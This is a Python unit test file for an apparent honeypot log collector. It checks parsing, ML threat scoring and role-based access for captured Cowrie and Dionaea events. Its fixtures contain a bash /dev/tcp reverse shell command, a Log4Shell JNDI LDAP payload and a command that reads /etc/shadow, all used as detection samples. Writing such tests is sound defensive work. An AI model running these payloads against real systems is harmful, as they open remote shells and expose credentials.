import unittest
import json
from fastapi import HTTPException
from app.services.honeypot_collector import honeypot_collector
from app.routers.honeypot_collector import (
    get_collector_stats,
    ingest_honeypot_log,
    replay_sample_honeypot_session,
    LogIngestRequest
)

class TestHoneypotCollector(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.analyst_user = {"username": "analyst", "role": "analyst", "full_name": "SOC Lead"}
        cls.viewer_user = {"username": "viewer", "role": "viewer", "full_name": "Auditor"}

    def test_01_cowrie_login_event_parsing(self):
        log_entry = {
            "eventid": "cowrie.login.failed",
            "src_ip": "198.51.100.33",
            "username": "admin",
            "password": "SuperSecretPassword123!",
            "session": "test-session-001"
        }
        parsed = honeypot_collector.parse_cowrie_event(log_entry)
        self.assertIsNotNone(parsed)
        self.assertEqual(parsed["source_ip"], "198.51.100.33")
        self.assertEqual(parsed["service"], "SSH")
        self.assertIn("Failed", parsed["event_type"])

        # Ingest and verify
        res = honeypot_collector.ingest_single_event(parsed)
        self.assertTrue(res["persisted"])
        self.assertIsNotNone(res["event_id"])

    def test_02_cowrie_rce_command_ml_classification(self):
        # Malicious reverse shell command
        log_entry = {
            "eventid": "cowrie.command.input",
            "src_ip": "198.51.100.44",
            "input": "bash -i >& /dev/tcp/198.51.100.44/4444 0>&1",
            "session": "test-session-002"
        }
        parsed = honeypot_collector.parse_cowrie_event(log_entry)
        self.assertIsNotNone(parsed)

        res = honeypot_collector.ingest_single_event(parsed)
        self.assertTrue(res["ml_threat"])
        self.assertEqual(res["severity"], "critical")
        self.assertGreater(res["confidence"], 0.8)

    def test_03_dionaea_log4j_event_parsing(self):
        log_entry = {
            "connection_type": "HTTP",
            "remote_host": "203.0.113.88",
            "local_port": 8080,
            "payload": "GET / HTTP/1.1\r\nUser-Agent: ${jndi:ldap://203.0.113.88:1389/Exploit}\r\n"
        }
        parsed = honeypot_collector.parse_dionaea_event(log_entry)
        self.assertIsNotNone(parsed)
        self.assertEqual(parsed["service"], "HTTP")

        res = honeypot_collector.ingest_single_event(parsed)
        self.assertTrue(res["persisted"])

    def test_04_replay_sample_session(self):
        res = replay_sample_honeypot_session(current_user=self.analyst_user)
        self.assertTrue(res["success"])
        self.assertGreaterEqual(res["replayed_events"], 4)
        self.assertGreater(honeypot_collector.stats["events_persisted"], 0)

    def test_05_collector_api_ingest(self):
        req = LogIngestRequest(
            source="cowrie",
            log_data=json.dumps({
                "eventid": "cowrie.command.input",
                "src_ip": "185.220.101.99",
                "input": "cat /etc/shadow; whoami",
                "session": "api-test-ses-1"
            })
        )
        res = ingest_honeypot_log(req, current_user=self.analyst_user)
        self.assertTrue(res["success"])
        self.assertEqual(res["events_ingested"], 1)

        # Verify viewer forbidden
        with self.assertRaises(HTTPException) as ctx:
            ingest_honeypot_log(req, current_user=self.viewer_user)
        self.assertEqual(ctx.exception.status_code, 403)

if __name__ == "__main__":
    unittest.main()
